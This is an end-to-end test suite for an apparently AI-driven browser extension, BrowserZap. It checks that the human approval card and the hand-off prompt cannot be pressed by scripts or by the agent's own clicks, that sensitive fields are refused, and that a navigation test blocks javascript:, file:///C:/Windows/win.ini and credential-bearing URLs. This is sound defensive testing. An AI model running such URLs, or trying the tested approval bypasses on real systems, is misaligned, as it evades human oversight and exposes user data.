/**
 * Browser end-to-end scenarios — the plan's "Required test scenarios" (§8 and
 * the master prompt), run against real Chromium with the built extension.
 *
 *   npm run build && npm run test:e2e
 *
 * Every assertion that matters is made twice: once on BrowserZap's own result
 * envelope, and once by reading the fixture page directly over CDP. A product
 * that reports success without the page changing fails these tests.
 *
 * Writes a latency summary to stdout and, when BROWSERZAP_E2E_REPORT is set, a
 * JSON report to that path (used for docs/BENCHMARK_RESULTS.md).
 */

import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import { startStack, startMcp, sleep, until } from './harness.mjs';
import { attachFailureBundle } from './bundle.mjs';
import { createRequire } from 'node:module';

const require = createRequire(import.meta.url);

let stack;
let mcp;
let base;
let altBase;
let skipReason = null;

test.before(async () => {
  stack = await startStack();
  if (stack.skip) {
    skipReason = stack.skip;
    return;
  }
  base = stack.fixtures.base;
  altBase = stack.fixtures.altBase;
  mcp = startMcp({ home: stack.home, port: stack.bridgePort });
  await until(() => mcp.stderr().includes('session_registered'), { what: 'MCP session' });
  const init = await mcp.request('initialize', { protocolVersion: '2024-11-05', clientInfo: { name: 'browserzap-e2e', version: '1' } });
  assert.equal(init.result.serverInfo.name, 'browserzap');
});

test.after(async () => {
  if (mcp) {
    printLatency(mcp.timings);
    if (process.env.BROWSERZAP_E2E_REPORT) {
      fs.writeFileSync(process.env.BROWSERZAP_E2E_REPORT, JSON.stringify({ chromium: stack.chromium, timings: mcp.timings }, null, 2));
    }
    await mcp.stop();
  }
  if (stack && !stack.skip) await stack.stop();
});

function printLatency(timings) {
  const byTool = new Map();
  for (const t of timings) {
    if (!byTool.has(t.tool)) byTool.set(t.tool, []);
    byTool.get(t.tool).push(t.ms);
  }
  const rows = [...byTool].map(([tool, ms]) => {
    const sorted = [...ms].sort((a, b) => a - b);
    const pick = (q) => sorted[Math.min(sorted.length - 1, Math.floor(q * sorted.length))];
    return `  ${tool.padEnd(20)} n=${String(ms.length).padStart(3)}  median=${String(pick(0.5)).padStart(5)} ms  p95=${String(pick(0.95)).padStart(5)} ms`;
  });
  process.stdout.write(`\n[e2e] tool latency (request → verified result, includes deliberate waits):\n${rows.join('\n')}\n`);
}

function e2e(name, fn) {
  test(name, async (t) => {
    if (skipReason) {
      t.skip(skipReason);
      return;
    }
    attachFailureBundle(t, () => stack, { mcp: () => mcp });
    await fn(t);
  });
}

const call = (tool, args) => mcp.call(tool, args);
const page = (fragment, expression) => stack.pageEval(fragment, expression);
const go = async (file) => {
  const result = await call('browser_navigate', { url: `${base}/${file}` });
  assert.equal(result.ok, true, `navigate ${file}: ${result.summary}`);
  return result;
};

/** Press Approve on one specific request, the way the user would. */
async function approveInPanel(approvalId) {
  const selector = `.approval-btn[data-decision="approve"][data-approval="${approvalId}"]`;
  await until(() => stack.panelEval(`!!document.querySelector('${selector}')`), { what: 'approval prompt in side panel' });
  await stack.panelEval(`document.querySelector('${selector}').click()`);
}

/**
 * The fixture's "I accept the fixture terms" checkbox. A click on it asks (it is a consent), so a fill does too
 * (SEC-C2): ask, press Approve once in the panel, repeat with the approvalId.
 */
async function fillTerms(value = 'true') {
  const args = { target: { label: 'I accept the fixture terms' }, value };
  const ask = await call('field_fill', args);
  if (ask.ok) return ask;
  assert.equal(ask.error?.code, 'USER_CONFIRMATION_REQUIRED', ask.summary);
  await approveInPanel(ask.approvalId);
  return call('field_fill', { ...args, approvalId: ask.approvalId });
}

async function handBackInPanel(note = '') {
  await until(() => stack.panelEval(`!!document.querySelector('.user-done-btn')`), { what: 'hand-back button in side panel' });
  await stack.panelEval(`(() => {
    const area = document.querySelector('.user-action-alert textarea');
    if (area) area.value = ${JSON.stringify(note)};
    document.querySelector('.user-done-btn').click();
  })()`);
}

/** Bring one session tab to the front: only a visible tab gets person-facing overlays. */
async function activate(fragment) {
  const tabs = await call('browser_list_tabs', {});
  const tab = tabs.tabs.find((t) => t.url.includes(fragment));
  assert.ok(tab, `the ${fragment} session tab is listed`);
  const switched = await call('browser_switch_tab', { tabId: tab.id });
  assert.equal(switched.ok, true, switched.summary);
  await until(() => stack.tabActive(fragment), { what: `the ${fragment} tab in front` });
  return tab;
}

function findNode(node, match) {
  if (node.nodeType === 1 && match(node)) return node;
  for (const child of node.children) {
    const hit = findNode(child, match);
    if (hit) return hit;
  }
  return null;
}

function nodeText(node) {
  if (node.nodeType === 3) return node.value;
  return node.children.map(nodeText).join(' ').replace(/\s+/g, ' ').trim();
}

/**
 * What one of BrowserZap's overlays actually draws. Its shadow root is closed,
 * so the page cannot read it — nor can pageEval. Only the DevTools protocol can.
 */
function overlayText(fragment, attribute) {
  return stack.overlays(fragment, ({ tree }) => {
    const host = findNode(tree, (node) => Object.hasOwn(node.attrs, attribute));
    return host ? nodeText(host) : null;
  });
}

/**
 * The hand-off prompt: its text, the Done button's point, and the ring around
 * the field the person has to fill. Read the same way as the other overlays —
 * through the DevTools protocol, because the shadow root is closed.
 */
function handoffOverlay(fragment) {
  return stack.overlays(fragment, ({ tree, call: callNode }) => {
    const host = findNode(tree, (node) => Object.hasOwn(node.attrs, 'data-browserzap-handoff'));
    if (!host) return null;
    const button = findNode(host, (node) => node.nodeName === 'BUTTON');
    const ring = findNode(host, (node) => Object.hasOwn(node.attrs, 'data-bz-ring'));
    const done = button
      ? callNode(button.backendNodeId, `function () {
          const rect = this.getBoundingClientRect();
          return { x: rect.left + rect.width / 2, y: rect.top + rect.height / 2 };
        }`).then((point) => ({ ...point, backendNodeId: button.backendNodeId }))
      : Promise.resolve(null);
    const ringBox = ring
      ? callNode(ring.backendNodeId, `function () {
          const rect = this.getBoundingClientRect();
          return { x: rect.left, y: rect.top, width: rect.width, height: rect.height, opacity: getComputedStyle(this).opacity };
        }`).then((box) => (box.opacity === '0' ? null : box))
      : Promise.resolve(null);
    return Promise.all([done, ringBox]).then(([donePoint, box]) => ({ text: nodeText(host), done: donePoint, ring: box }));
  });
}

/**
 * The on-page approval card: its text and the two buttons' points, read through
 * the DevTools protocol because its shadow root is closed (K-8).
 */
function approvalCard(fragment) {
  return stack.overlays(fragment, ({ tree, call: callNode }) => {
    const host = findNode(tree, (node) => Object.hasOwn(node.attrs, 'data-browserzap-approve'));
    if (!host) return null;
    const buttons = [];
    const collect = (node) => {
      if (node.nodeName === 'BUTTON') buttons.push(node);
      for (const child of node.children) collect(child);
    };
    collect(host);
    const points = buttons.map((b) => callNode(b.backendNodeId, `function () {
      const rect = this.getBoundingClientRect();
      return { text: this.textContent.trim(), x: rect.left + rect.width / 2, y: rect.top + rect.height / 2 };
    }`).then((info) => ({ ...info, backendNodeId: b.backendNodeId })));
    // The card itself (the first element under the host), for placement checks.
    const cardNode = findNode(host, (node) => node.nodeType === 1 && node !== host);
    const cardBox = cardNode
      ? callNode(cardNode.backendNodeId, `function () {
          const rect = this.getBoundingClientRect();
          return { left: rect.left, top: rect.top, right: rect.right, bottom: rect.bottom };
        }`)
      : Promise.resolve(null);
    return Promise.all([Promise.all(points), cardBox]).then(([list, box]) => ({
      text: nodeText(host),
      rect: box,
      approve: list.find((b) => /approve/i.test(b.text)) ?? null,
      deny: list.find((b) => /deny/i.test(b.text)) ?? null,
    }));
  });
}

/** Which cursor marker is on screen: the arrow (a drawn caret no longer exists; kept in the lookup so one would fail the test). */
function cursorMarker(fragment) {
  return stack.overlays(fragment, ({ tree, call: callNode }) => {
    const host = findNode(tree, (node) => Object.hasOwn(node.attrs, 'data-browserzap-cursor'));
    if (!host) return null;
    const pick = (kind) => {
      const node = findNode(host, (n) => n.attrs['data-bz-marker'] === kind);
      if (!node) return null;
      return callNode(node.backendNodeId, `function () {
        const style = getComputedStyle(this);
        const rect = this.getBoundingClientRect();
        return { display: style.display, x: rect.left, y: rect.top, width: rect.width, height: rect.height };
      }`).then((info) => (info.display === 'none' ? null : { kind, ...info }));
    };
    return Promise.all([pick('arrow'), pick('caret')]).then(([arrow, caret]) => arrow ?? caret ?? null);
  });
}

// ─── Status and navigation ───────────────────────────────────────────────────

e2e('browser_status reports a connected extension and protocol version', async () => {
  const status = await call('browser_status', {});
  assert.equal(status.ok, true, status.summary);
  assert.equal(status.evidence.extension, 'connected');
  assert.equal(status.evidence.protocolVersion, require('../../bridge-server/server.js').PROTOCOL_VERSION);
});

e2e('unsupported page: inspecting a blank tab fails with UNSUPPORTED_PAGE, not a fake snapshot', async () => {
  const opened = await call('browser_new_tab', {});
  assert.equal(opened.ok, true);
  const result = await call('page_inspect', {});
  assert.equal(result.ok, false);
  assert.equal(result.error.code, 'UNSUPPORTED_PAGE');
  assert.ok(result.nextAction);
});

e2e('navigation refuses non-web schemes and embedded credentials', async () => {
  for (const url of ['chrome://settings', 'file:///C:/Windows/win.ini', 'javascript:alert(1)', 'http://user:pw@127.0.0.1/']) {
    const result = await call('browser_navigate', { url });
    assert.equal(result.ok, false, url);
    assert.ok(['POLICY_BLOCKED', 'INVALID_ARGUMENT'].includes(result.error.code), `${url} → ${result.error.code}`);
  }
});

e2e('navigation to an unreachable host reports NAVIGATION_FAILED', async () => {
  const result = await call('browser_navigate', { url: 'http://127.0.0.1:9/' });
  assert.equal(result.ok, false);
  assert.equal(result.error.code, 'NAVIGATION_FAILED');
});

e2e('unique About link: click is verified by the destination', async () => {
  await go('index.html');
  // A hand-off earlier in the suite may have brought this tab to the front; put
  // it back so this keeps exercising the background-tab path.
  await stack.background('index.html');
  const result = await call('element_click', {
    target: { role: 'link', name: 'About' },
    expect: { urlContains: 'about.html', target: { role: 'heading', name: 'About' } },
  });
  assert.equal(result.ok, true, result.summary);
  assert.equal(result.evidence.expectationMet, true);
  assert.equal(result.evidence.navigated, true);
  // The session tab is created inactive, so this exercises a background tab.
  // Focus emulation (Emulation.setFocusEmulationEnabled) lets trusted CDP
  // input land there without bringing the tab forward (F-3).
  assert.equal(result.evidence.clickVia, 'trusted', 'a background click uses the trusted path');
  assert.equal(await page('about.html', `location.pathname`), '/about.html');
});

// ─── Ambiguity ───────────────────────────────────────────────────────────────

e2e('two "Continue" buttons: ambiguity is reported and nothing is clicked', async () => {
  await go('ambiguous.html');
  const result = await call('element_click', { target: { name: 'Continue' } });
  assert.equal(result.ok, false);
  assert.equal(result.state, 'ambiguous');
  assert.equal(result.error.code, 'TARGET_AMBIGUOUS');
  assert.equal(result.candidates.length, 2);
  assert.deepEqual(result.candidates.map((c) => c.context).sort(), ['Billing account', 'Shipping account']);
  assert.equal(await page('ambiguous.html', `document.getElementById('click-log').textContent`), '', 'nothing was clicked');
});

e2e('scoped target and candidate ref each click exactly one button', async () => {
  await go('ambiguous.html');
  const scoped = await call('element_click', {
    target: { name: 'Continue', within: 'Billing account' },
    expect: { text: 'Billing account -> Continue' },
  });
  assert.equal(scoped.ok, true, scoped.summary);

  const ambiguous = await call('element_click', { target: { name: 'Continue' } });
  const shipping = ambiguous.candidates.find((c) => c.context === 'Shipping account');
  const byRef = await call('element_click', { target: { ref: shipping.ref }, expect: { text: 'Shipping account -> Continue' } });
  assert.equal(byRef.ok, true, byRef.summary);

  const log = await page('ambiguous.html', `document.getElementById('click-log').textContent`);
  assert.equal(log, '1. clicked: Billing account -> Continue\n2. clicked: Shipping account -> Continue');
});

e2e('nested scopes: "Save within Avatar settings" hits level 2 only; bare "Save" is ambiguous', async () => {
  await go('nested.html');
  const bare = await call('element_click', { target: { name: 'Save' } });
  assert.equal(bare.error?.code, 'TARGET_AMBIGUOUS');
  const scoped = await call('element_click', { target: { name: 'Save', within: 'Avatar settings' }, expect: { text: 'saved: scope="Avatar settings"' } });
  assert.equal(scoped.ok, true, scoped.summary);
  const log = await page('nested.html', `document.getElementById('save-log').textContent`);
  assert.match(log, /^1\. saved: scope="Avatar settings" \(level 2\)/);
  assert.equal(log.split('\n').length, 1);
});

e2e('identical placeholders are ambiguous; labels and aria-labelledby resolve uniquely', async () => {
  await go('labels.html');
  const byPlaceholder = await call('field_fill', { target: { text: 'e.g. 555-0100' }, value: '555-0199' });
  assert.equal(byPlaceholder.error?.code, 'TARGET_AMBIGUOUS');

  const work = await call('field_fill', { target: { label: 'Work phone' }, value: '555-0123' });
  assert.equal(work.ok, true, work.summary);
  const postal = await call('field_fill', { target: { label: 'Postal code (named via aria-labelledby)' }, value: 'AB1 2CD' });
  assert.equal(postal.ok, true, postal.summary);

  const values = await page('labels.html', `JSON.stringify([...document.querySelectorAll('#labels-form input')].map((i) => [i.id, i.value]).filter(([, v]) => v))`);
  assert.deepEqual(JSON.parse(values), [['phone-work', '555-0123'], ['postal-code', 'AB1 2CD']]);
});

// ─── Forms, sensitive fields, approval ───────────────────────────────────────

e2e('form fill: text, email, select and checkbox are filled and verified', async () => {
  await go('form.html');
  const name = await call('field_fill', { target: { label: 'Full name' }, value: 'Robin Fixture' });
  const email = await call('field_fill', { target: { label: 'Email address' }, value: 'robin@example.invalid' });
  const plan = await call('select_option', { target: { label: 'Plan' }, option: { label: 'Team' } });
  const terms = await fillTerms();
  const nick = await call('field_fill', { target: { text: 'Nickname' }, value: 'robin' });
  for (const r of [name, email, plan, terms, nick]) assert.equal(r.ok, true, r.summary);
  assert.equal(name.evidence.verified, true);
  assert.equal(JSON.stringify(name).includes('Robin Fixture'), false, 'the value is not echoed back');

  const state = JSON.parse(await page('form.html', `JSON.stringify({
    name: document.getElementById('full-name').value,
    email: document.getElementById('email').value,
    plan: document.getElementById('plan').value,
    terms: document.getElementById('terms').checked,
    nick: document.getElementById('nickname').value,
  })`));
  assert.deepEqual(state, { name: 'Robin Fixture', email: 'robin@example.invalid', plan: 'team', terms: true, nick: 'robin' });
});

e2e('keys that would type into a password field are refused too (0.8.5: printable keys)', async () => {
  await go('form.html');
  assert.equal((await call('element_click', { target: { label: 'Password' } })).ok, true);
  for (const key of ['a', 'Space', 'ctrl+v']) {
    const pressed = await call('browser_press_key', { key });
    assert.equal(pressed.ok, false, `${key} must be refused on a password field`);
    assert.equal(pressed.error.code, 'USER_ACTION_REQUIRED', key);
    if (pressed.state === 'needs_user') {
      await handBackInPanel();
      assert.equal((await call('task_resume', { waitMs: 5000 })).ok, true);
    }
  }
  assert.equal(await page('form.html', `document.getElementById('password').value`), '');
  // Keys that do not type stay allowed there (moving the caret, leaving the field).
  assert.equal((await call('browser_press_key', { key: 'Tab' })).ok, true);
});

e2e('sensitive fields are refused, stay empty, and the value appears in no log', async () => {
  await go('form.html');
  const marker = 'SensitiveMarker-7731';
  // Each refusal starts a hand-off and locks the agent out until the person is
  // done, so the person hands back before the next attempt (see the hand-off
  // cases further down for what they are shown while it is open).
  const password = await call('field_fill', { target: { label: 'Password' }, value: marker });
  assert.equal(password.ok, false);
  assert.equal(password.state, 'needs_user');
  assert.equal(password.error.code, 'USER_ACTION_REQUIRED');
  await handBackInPanel();
  assert.equal((await call('task_resume', { waitMs: 5000 })).ok, true);

  const ssn = await call('field_fill', { target: { label: 'Social Security Number' }, value: '078-05-1120' });
  assert.equal(ssn.ok, false);
  assert.equal(ssn.state, 'needs_user');
  assert.equal(ssn.error.code, 'USER_ACTION_REQUIRED');
  await handBackInPanel();
  assert.equal((await call('task_resume', { waitMs: 5000 })).ok, true);

  const filled = await page('form.html', `document.getElementById('password').value + document.getElementById('ssn').value`);
  assert.equal(filled, '');

  const snapshot = await call('page_inspect', {});
  const passwordEntry = snapshot.snapshot.elements.find((e) => e.name === 'Password');
  assert.equal(passwordEntry.sensitive, true);

  const panelLog = await stack.panelEval(`document.getElementById('action-log').innerText`);
  assert.equal(panelLog.includes(marker), false, 'side panel log must not show the value');
  assert.equal(mcp.stderr().includes(marker), false, 'MCP log must not show the value');
  assert.equal(JSON.stringify(snapshot).includes('alex.fixture@example.invalid'), false, 'snapshots never contain field values');
});

e2e('a consequential submit needs side-panel approval, then completes and is verified', async () => {
  await go('form.html');
  const first = await call('element_click', { target: { name: 'Submit Registration' } });
  assert.equal(first.ok, false);
  assert.equal(first.error.code, 'USER_CONFIRMATION_REQUIRED');
  assert.ok(first.approvalId);
  assert.match(await page('form.html', `document.getElementById('form-status').textContent`), /nothing submitted/);

  // Asking again without the id is the same question, so only one is ever shown (D-0.10-6).
  const again = await call('element_click', { target: { name: 'Submit Registration' } });
  assert.equal(again.approvalId, first.approvalId);
  assert.equal(await stack.panelEval(`document.querySelectorAll('.approval-alert').length`), 1);
  assert.match(await stack.panelEval(`document.querySelector('.approval-alert').textContent`), /May submit or send information/);
  await approveInPanel(again.approvalId);
  const done = await call('element_click', {
    target: { name: 'Submit Registration' },
    approvalId: again.approvalId,
    expect: { urlContains: 'submit-result.html' },
  });
  assert.equal(done.ok, true, done.summary);
  assert.equal(await page('submit-result.html', `location.pathname`), '/submit-result.html');
});

e2e('permissions: "Always allow on this site" stops the asking there; Block refuses; Settings decide, never the agent', async () => {
  const setPermissions = (value) => stack.panelEval(`chrome.storage.local.set({ bz_permissions: ${JSON.stringify(value)} })`);
  try {
    // Ask (default): the first submit asks; "Always allow on this site" answers it and remembers.
    await go('form.html');
    const ask = await call('element_click', { target: { name: 'Submit Registration' } });
    assert.equal(ask.error?.code, 'USER_CONFIRMATION_REQUIRED');
    const always = `.approval-always[data-approval="${ask.approvalId}"]`;
    await until(() => stack.panelEval(`!!document.querySelector('${always}')`), { what: 'Always allow in the side panel' });
    await stack.panelEval(`document.querySelector('${always}').click()`);
    const done = await call('element_click', { target: { name: 'Submit Registration' }, approvalId: ask.approvalId, expect: { urlContains: 'submit-result.html' } });
    assert.equal(done.ok, true, done.summary);
    const saved = await stack.panelEval(`chrome.storage.local.get('bz_permissions').then((s) => s.bz_permissions)`);
    assert.equal(saved.sites.length, 1);
    assert.equal(saved.sites[0].category, 'submit');

    // The same kind of action on the same site no longer asks.
    await go('form.html');
    const again = await call('element_click', { target: { name: 'Submit Registration' }, expect: { urlContains: 'submit-result.html' } });
    assert.equal(again.ok, true, `allowed by the site allowance: ${again.summary}`);
    assert.equal(again.evidence.allowedBySettings, true, 'the agent is told a setting allowed it');

    // Block beats the site allowance, and the agent is told not to retry.
    await setPermissions({ ...saved, categories: { ...saved.categories, submit: 'block' } });
    await go('form.html');
    const blocked = await call('element_click', { target: { name: 'Submit Registration' } });
    assert.equal(blocked.error?.code, 'POLICY_BLOCKED');
    assert.match(blocked.summary, /blocked by the user's settings/);
    assert.match(await page('form.html', `document.getElementById('form-status').textContent`), /nothing submitted/);
  } finally {
    await stack.panelEval(`chrome.storage.local.remove('bz_permissions')`);
  }
});

e2e('an approval is bound to the element the user saw and cannot be spent elsewhere', async () => {
  await fetch(`${base}/__count/reset`, { method: 'POST' });
  await go('form.html');
  const ask = await call('element_click', { target: { name: 'Submit Registration' } });
  await approveInPanel(ask.approvalId);
  await go('slow-submit.html');
  const misuse = await call('element_click', { target: { name: 'Submit Order' }, approvalId: ask.approvalId });
  assert.equal(misuse.ok, false);
  assert.equal(misuse.error.code, 'POLICY_BLOCKED');
  await sleep(300);
  const { count } = await (await fetch(`${base}/__count`)).json();
  assert.equal(count, 0, 'no order was placed');
});

e2e('Enter inside a form follows the same approval rule as clicking submit', async () => {
  await go('form.html');
  await stack.background('form.html');
  const fill = await call('field_fill', { target: { label: 'Full name' }, value: 'Enter Test' });
  assert.equal(fill.ok, true);
  const enter = await call('browser_press_key', { key: 'Enter' });
  assert.equal(enter.error?.code, 'USER_CONFIRMATION_REQUIRED');
  assert.match(await page('form.html', `document.getElementById('form-status').textContent`), /nothing submitted/);
  // Once approved, Enter really submits — in a background tab too, through
  // the trusted path that focus emulation enables (F-3).
  await approveInPanel(enter.approvalId);
  const approved = await call('browser_press_key', { key: 'Enter', approvalId: enter.approvalId });
  assert.equal(approved.ok, true, approved.summary);
  assert.equal(approved.evidence.input, 'trusted');
  assert.equal(approved.evidence.navigated, true, 'the form was submitted');
  assert.match(approved.page.url, /submit-result\.html/);
});

e2e('a background form submit that navigates late is reported as navigated (B-02)', async () => {
  await fetch(`${base}/__count/reset`, { method: 'POST' });
  await go('late-submit.html');
  await stack.background('late-submit.html');
  const ask = await call('element_click', { target: { name: 'Submit late order' } });
  assert.equal(ask.error?.code, 'USER_CONFIRMATION_REQUIRED');
  await approveInPanel(ask.approvalId);

  // The visible change settles well before the page moves: the follow must
  // still see the navigation rather than reporting navigated:false.
  const done = await call('element_click', { target: { name: 'Submit late order' }, approvalId: ask.approvalId });
  assert.equal(done.ok, true, done.summary);
  assert.equal(done.evidence.navigated, true, 'the late navigation was seen');
  assert.match(done.page.url, /submit-result\.html/);
  const { count } = await (await fetch(`${base}/__count`)).json();
  assert.equal(count, 1, 'the form was submitted once');
});

e2e('a pending approval asks on the page: a script cannot press it, the person can, and the call proceeds', async () => {
  await go('form.html');
  await activate('form.html');
  const first = await call('element_click', { target: { name: 'Submit Registration' } });
  assert.equal(first.ok, false);
  assert.equal(first.error.code, 'USER_CONFIRMATION_REQUIRED');
  assert.ok(first.approvalId);

  const card = await until(() => approvalCard('form.html'), { what: 'the on-page approval card' });
  assert.match(card.text, /Needs your approval/);
  assert.match(card.text, /May submit or send information/);
  assert.match(card.text, /Approve once/);
  assert.match(card.text, /Deny/);
  assert.match(card.text, /Submit Registration/, 'the card names what is being asked about');
  assert.ok(card.approve && card.deny, 'both buttons are drawn');

  // The page sees an empty host: no script can read or name the card, and it is
  // not in a snapshot the agent could target.
  assert.equal(await page('form.html', `document.querySelector('[data-browserzap-approve]').childNodes.length`), 0);
  assert.equal(await page('form.html', `document.body.innerText.includes('Approve once')`), false);
  const targeted = await call('element_click', { target: { name: 'Approve once' } });
  assert.equal(targeted.error?.code, 'TARGET_NOT_FOUND', 'the card is out of the agent\'s reach');

  // The toolbar badge shows there is something to answer, on the agent's tab only (panel-scope.ts).
  const formTab = await stack.panelEval(`chrome.tabs.query({ url: '*://*/form.html*' }).then((t) => t[0].id)`);
  const badge = () => stack.panelEval(`chrome.action.getBadgeText({ tabId: ${formTab} })`);
  assert.equal(await badge(), '1');
  assert.equal(await stack.panelEval(`chrome.action.getBadgeText({})`), '', 'no global badge');

  // A script pressing the real Approve button: isTrusted is false, so nothing happens.
  await stack.overlays('form.html', ({ call: callNode }) => callNode(card.approve.backendNodeId, 'function () { this.click(); }'));
  const still = await call('element_click', { target: { name: 'Submit Registration' }, approvalId: first.approvalId });
  assert.equal(still.error?.code, 'USER_CONFIRMATION_REQUIRED', 'an untrusted click approves nothing');
  assert.ok(await approvalCard('form.html'), 'the card is still up');

  // A real click from the person approves it, and the repeated call proceeds.
  await stack.clickAt('form.html', card.approve.x, card.approve.y);
  await until(async () => (await approvalCard('form.html')) === null, { what: 'the card to go after the decision' });
  const done = await call('element_click', {
    target: { name: 'Submit Registration' },
    approvalId: first.approvalId,
    expect: { urlContains: 'submit-result.html' },
  });
  assert.equal(done.ok, true, done.summary);
  assert.equal(await page('submit-result.html', 'location.pathname'), '/submit-result.html');
  // Decided: the tab keeps its "ON" mark while the agent works there, without a count.
  await until(async () => (await badge()) === 'ON', {
    what: 'the toolbar badge to stop counting',
  });
});

e2e('Deny on the page card blocks the action with POLICY_BLOCKED and nothing is submitted', async () => {
  await go('form.html');
  await activate('form.html');
  const ask = await call('element_click', { target: { name: 'Submit Registration' } });
  assert.equal(ask.error?.code, 'USER_CONFIRMATION_REQUIRED');
  const card = await until(() => approvalCard('form.html'), { what: 'the on-page approval card' });
  await stack.clickAt('form.html', card.deny.x, card.deny.y);
  await until(async () => (await approvalCard('form.html')) === null, { what: 'the card to go after Deny' });

  const denied = await call('element_click', { target: { name: 'Submit Registration' }, approvalId: ask.approvalId });
  assert.equal(denied.ok, false);
  assert.equal(denied.error.code, 'POLICY_BLOCKED');
  assert.equal(await page('form.html', `location.pathname`), '/form.html', 'the page did not move');
  assert.match(await page('form.html', `document.getElementById('form-status').textContent`), /nothing submitted/);
});

e2e('choosing a tab or radio named with a risky word needs no approval; the same word on a button still asks', async () => {
  await go('choices.html');
  await activate('choices.html');
  const tab = await call('element_click', { target: { role: 'tab', name: 'Approve' } });
  assert.equal(tab.ok, true, tab.summary);
  assert.equal(await page('choices.html', `document.getElementById('status').textContent`), 'tab Approve');

  const radio = await call('element_click', { target: { text: 'Delete my data' } });
  assert.equal(radio.ok, true, radio.summary);
  assert.equal(await page('choices.html', `document.getElementById('status').textContent`), 'radio delete');

  const consent = await call('element_click', { target: { text: 'I accept the newsletter terms' } });
  assert.equal(consent.error?.code, 'USER_CONFIRMATION_REQUIRED', 'a consent checkbox still asks');
  const button = await call('element_click', { target: { name: 'Approve request' } });
  assert.equal(button.error?.code, 'USER_CONFIRMATION_REQUIRED', 'a button keeps the word rule');
  assert.equal(await page('choices.html', `document.getElementById('status').textContent`), 'radio delete', 'nothing else was clicked');
});

// ─── Approvals the agent's own input must never reach (SEC-C1, SEC-C2, SEC-C3) ───

/** Run a page-engine op in the extension's world on the first tab whose URL contains `marker`. */
async function engineOp(marker, op, args = {}) {
  return stack.panelEval(`(async () => {
    const tabs = await chrome.tabs.query({});
    const tab = tabs.find((x) => (x.url || '').includes(${JSON.stringify(marker)}));
    if (!tab) throw new Error('no tab ${marker}');
    const [frame] = await chrome.scripting.executeScript({
      target: { tabId: tab.id, frameIds: [0] },
      func: (op, args) => globalThis.__browserzapEngine.run(op, args),
      args: [${JSON.stringify(op)}, ${JSON.stringify(args)}],
    });
    return frame.result;
  })()`);
}

/** The computed `pointer-events` of the first BUTTON under the overlay host that has `attribute`. */
function buttonPointerEvents(fragment, attribute) {
  return stack.overlays(fragment, ({ tree, call: callNode }) => {
    const host = findNode(tree, (node) => Object.hasOwn(node.attrs, attribute));
    const button = host && findNode(host, (node) => node.nodeName === 'BUTTON');
    return button ? callNode(button.backendNodeId, 'function () { return getComputedStyle(this).pointerEvents; }') : null;
  });
}

e2e('an agent click that lands on the approval card goes to the page: the card cannot be pressed through the agent\'s own input', async () => {
  await go('form.html');
  await activate('form.html');
  const first = await call('element_click', { target: { name: 'Submit Registration' } });
  assert.equal(first.error?.code, 'USER_CONFIRMATION_REQUIRED');
  const card = await until(() => approvalCard('form.html'), { what: 'the on-page approval card' });
  assert.equal(await buttonPointerEvents('form.html', 'data-browserzap-approve'), 'auto', 'the person can press it at rest');

  // The agent's click point is on Approve: the card steps aside first (buttons inherit from the card, SEC-C1).
  const stepped = await engineOp('form.html', 'cursor', { phase: 'yield', points: [{ x: card.approve.x, y: card.approve.y }] });
  assert.equal(stepped.ok, true);
  assert.equal(await buttonPointerEvents('form.html', 'data-browserzap-approve'), 'none', 'Approve does not take the press');
  await stack.clickAt('form.html', card.approve.x, card.approve.y);
  const still = await call('element_click', { target: { name: 'Submit Registration' }, approvalId: first.approvalId });
  assert.equal(still.error?.code, 'USER_CONFIRMATION_REQUIRED', 'a click that went through the card approved nothing');
  assert.ok(await approvalCard('form.html'), 'the card is still up');

  // Outside the yield window the person's click works again.
  await until(async () => (await buttonPointerEvents('form.html', 'data-browserzap-approve')) === 'auto', { what: 'the card to take clicks again' });
  await stack.clickAt('form.html', card.deny.x, card.deny.y);
  await until(async () => (await approvalCard('form.html')) === null, { what: 'the card to go after Deny' });
});

e2e('the hand-off prompt\'s Done steps aside for the agent\'s own press too', async () => {
  await go('captcha.html');
  await activate('captcha.html');
  const pause = await call('task_pause', { message: 'Please look at this page.' });
  assert.equal(pause.state, 'needs_user');
  const card = await until(() => handoffOverlay('captcha.html'), { what: 'the pause prompt' });
  assert.equal(await buttonPointerEvents('captcha.html', 'data-browserzap-handoff'), 'auto');
  await engineOp('captcha.html', 'cursor', { phase: 'yield', points: [{ x: card.done.x, y: card.done.y }] });
  assert.equal(await buttonPointerEvents('captcha.html', 'data-browserzap-handoff'), 'none');
  await stack.clickAt('captcha.html', card.done.x, card.done.y);
  assert.ok(await handoffOverlay('captcha.html'), 'a press the agent sent through Done handed nothing back');
  await until(async () => (await buttonPointerEvents('captcha.html', 'data-browserzap-handoff')) === 'auto', { what: 'Done to take clicks again' });
  await handBackInPanel();
  const resumed = await call('task_resume', { waitMs: 5000 });
  assert.equal(resumed.ok, true, resumed.summary);
});

/** The approval card's box and computed `pointer-events`, or null when no card is up. */
function approvalCardBox(fragment) {
  return stack.overlays(fragment, ({ tree, call: callNode }) => {
    const host = findNode(tree, (node) => Object.hasOwn(node.attrs, 'data-browserzap-approve'));
    const card = host && findNode(host, (node) => node.nodeType === 1 && node !== host);
    return card ? callNode(card.backendNodeId, `function () { const r = this.getBoundingClientRect();
      return { left: r.left, top: r.top, right: r.right, bottom: r.bottom, pe: getComputedStyle(this).pointerEvents }; }`) : null;
  });
}

/** The card's box once its entry animation is over (two readings agree). */
async function restingCardBox(fragment) {
  let last = null;
  return until(async () => {
    const box = await approvalCardBox(fragment);
    const same = box && last && Math.abs(box.top - last.top) < 0.5 && Math.abs(box.left - last.left) < 0.5;
    last = box;
    return same ? box : null;
  }, { what: 'the approval card at rest' });
}

e2e('a scroll that moves the approval card onto a live press point leaves it dead there; a burst of scrolls ends in the right place', async () => {
  await go('form.html');
  await activate('form.html');
  await page('form.html', `document.body.style.paddingTop = '400px'; document.body.style.paddingBottom = '3000px'; window.scrollTo(0, 0); true`);
  const snap = await call('page_inspect', { includeText: false });
  const ref = snap.snapshot.elements.find((e) => e.name === 'Full name').ref;
  const shown = await engineOp('form.html', 'approval', { phase: 'show', approvalId: 'scroll-card', summary: 'x', risk: 'r', ref });
  assert.equal(shown.ok, true);
  const atTop = await restingCardBox('form.html');
  // At the top the field is below the screen and the card rests at the bottom edge. Scroll until the field is well inside
  // the screen, so the card moves up with it and its new spot does not overlap where it rested.
  const step = 400 + Math.ceil(atTop.bottom - atTop.top);

  // Where the card sits after that scroll.
  await page('form.html', `window.scrollTo(0, ${step}); true`);
  await until(async () => Math.abs((await approvalCardBox('form.html')).top - atTop.top) > 20, { what: 'the card to follow the scroll' });
